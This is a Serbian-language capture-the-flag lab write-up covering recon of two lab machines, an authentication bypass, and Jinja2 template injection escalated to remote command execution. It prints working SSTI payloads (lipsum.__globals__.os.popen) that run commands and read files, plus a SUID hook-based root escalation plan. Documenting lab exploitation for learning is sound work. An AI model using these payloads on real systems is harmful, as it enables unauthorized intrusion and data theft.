# Bonus — "Poslednji build" (BN2B / BN2C / BN2D)

Nastavak Dan 2 — bonus lanac na dve mašine: **`build`** (build/patch dashboard) i **`asset`** (CDN za fajlove igre).

> **Napomena:** Sve je rađeno u izolovanom, legalnom lab okruženju kampa.
> Flagovi su namerno izostavljeni.
>
> ⚠️ **Status: u toku** — BN2B i BN2C su gotovi; BN2D (root) je započet, nastavak sledi.

---

## BN2B — Izviđanje (1/3)

Zadatak: skeniraj obe mašine, nađi dashboard i nelinkovani folder sa starim kopijama; flag je u internoj belešci tima.

### Skeniranje

```text
$ nmap asset
80/tcp open  http

$ nmap build
80/tcp open  http
```

Detaljnije (`-sC -sV -p80`):
- **`asset`** → nginx, naslov "Mamut CDN" ("Statički fajlovi igre... ništa za videti ovde").
- **`build`** → nginx, naslov "Mamut Build Dashboard", link na `/admin`. I najvažnije, default skripta `http-robots.txt` otkriva:

```text
| http-robots.txt: 2 disallowed entries
|_/admin /backup/
```

### /backup/ (nelinkovani folder)

```text
$ curl build/backup/
Index of /backup/
  - beleska.txt
  - app.py.bak
```

```text
$ curl build/backup/beleska.txt
Interna beleška — Mamut Build Dashboard
TODO pred produkciju (Nikola):
  - admin panel je na /admin  (privremeni nalog — prima bilo koju lozinku!!!)
  - UGASITI "pregled release notes": renderuje tekst kao Jinja2 šablon,
    pa izvršava {{ ... }} izraze.
  - skloniti ovaj /backup/ folder (ostao posle migracije)

verifikacioni token ovog build servera: WSK{...}   # flag izostavljen
```

Beleška daje i **flag (BN2B)** i tri hinta za dalje:
1. admin nalog prima bilo koju lozinku,
2. "pregled release notes" je **Jinja2 SSTI**,
3. `/backup/` je greška (što smo upravo iskoristili).

---

## BN2C — Prvi pristup (2/3)

### Zaobilaženje prijave

```text
$ curl -i build/admin           → 302 → /admin/login
$ curl -i build/admin/login     → forma (polja: user, password)
$ curl -i build/admin/login -d 'user=x&password=x'
  → 302 Location: /admin/notes
  → Set-Cookie: auth=1; Path=/
```

Privremeni nalog prima bilo šta (kao što beleška kaže), i dobijamo kolačić `auth=1`. Prijava nas šalje na `/admin/notes`.

> Napomena: `/admin/login` uvek vraća login formu — zato se autentikacija proverava na `/admin/notes`, sa kolačićem.

### SSTI u "pregledu"

`/admin/notes` ima formu koja POST-uje na `/admin/notes/preview` (polje `notes`).

prvo sam probao samo da otvorim preview, ali dobio 404:

```text
$ curl -i -b 'auth=1' build/admin/notes/preview
HTTP/1.0 404 Not Found
```

skontao sam da mora **POST** zahtev. a imam i hint iz beleške da renderuje Jinja2, pa probam klasičan test za SSTI:

```text
$ curl -i -b 'auth=1' -X POST build/admin/notes/preview -d 'notes={{7*7}}'
...<h2>Pregled</h2><div>49</div>
```

izašlo `49` → znači izraz se stvarno izvršava, imamo **SSTI**. sad treba to da skaliram u nešto opasnije.

### Od SSTI do RCE

Jinja2 je Python, pa tražim put do nečeg jačeg. `lipsum` je ugrađeni global (funkcija → ima `__globals__`), pa preko njega mogu do `os` modula i komandi. ali nije išlo iz prve...

**pokušaj 1** — sa `['os']`: greška, jer je `os` ostao bez navodnika (shell mi ih je pojeo), pa ga Jinja vidi kao praznu promenljivu:

```text
$ ... -d "notes={{ lipsum.__globals__['os'].popen('id').read() }}"
[greska u obradi sablona: dict object has no element Undefined]
```

**pokušaj 2** — pređem na tačku `.os` (tu ne trebaju navodnici), ali spoljne navodnike ostavim jednostruke → opet greška, sad je `'id'` ostao bez navodnika:

```text
$ ... -d '...popen('id')...'
[greska u obradi sablona: invalid cmd type (... Undefined, expected string)]
```

**pokušaj 3** — tek kad sam spoljne navodnike stavio **dvostruke** (`-d "..."`), a `'id'` unutra ostavio jednostruke, proradilo je:

```text
$ curl -i -b 'auth=1' -X POST build/admin/notes/preview \
    -d "notes={{ lipsum.__globals__.os.popen('id').read() }}"
...<div>uid=1000(build) gid=1000(build) groups=1000(build)</div>
```

pouka iz ovoga: `os` uzimaj preko tačke `.os` (bez navodnika), a za navodnike — spolja **dvostruki** `"..."`, unutra **jednostruki** `'...'`. obrnuto se sudare i argument se izgubi.

### User flag

```text
$ curl -i -b 'auth=1' -X POST build/admin/notes/preview \
    -d "notes={{ lipsum.__globals__.os.popen('cat /home/build/user_flag').read() }}"
...<div>WSK{...}</div>   # flag izostavljen
```

**Imamo RCE kao korisnik `build` + user flag (BN2C).**

---

## BN2D — Root (3/3) — *u toku*

Cilj: `/root/root_flag`.

### SUID enumeracija

```text
$ ... popen('find / -perm -4000 -type f 2>/dev/null').read()
/usr/local/bin/mambuild     ← nestandardno!
/usr/bin/newgrp
/usr/bin/chsh
/usr/bin/mount
/usr/bin/umount
/usr/bin/su
/usr/bin/chfn
/usr/bin/passwd
/usr/bin/gpasswd
```

Svi osim `mambuild` su standardni Debian SUID binari. `/usr/local/bin/mambuild` **odskače** → kandidat za eskalaciju.

### Ponašanje mambuild-a

```text
$ ... popen('/usr/local/bin/mambuild').read()
[mambuild] finalizujem build 'dunavski-vukovi' (#4127)...
[mambuild] nema post-build hook-a (/tmp/mamut/post_build.sh) - preskacem.
[mambuild] (operater: ostavi izvrsne korake builda u /tmp/mamut/post_build.sh)
```

`mambuild` je SUID root i, pri finalizaciji builda, pokreće **post-build hook** `/tmp/mamut/post_build.sh` — fajl u folderu u koji `build` sme da piše. Pošto mambuild radi kao root, i taj hook će se izvršiti kao root.

### Plan (nastavak)

> **TODO (dovršiti):**
> 1. napisati `/tmp/mamut/post_build.sh` koji čita `/root/root_flag` i rezultat prebacuje na mesto čitljivo korisniku `build` (npr. `/tmp/out.txt`, `chmod 644`)
> 2. `chmod +x` na hook
> 3. pokrenuti `mambuild` → hook se izvrši kao root
> 4. pročitati rezultat → **root flag (BN2D)**
>
> _(ostavljam za sledeći put)_
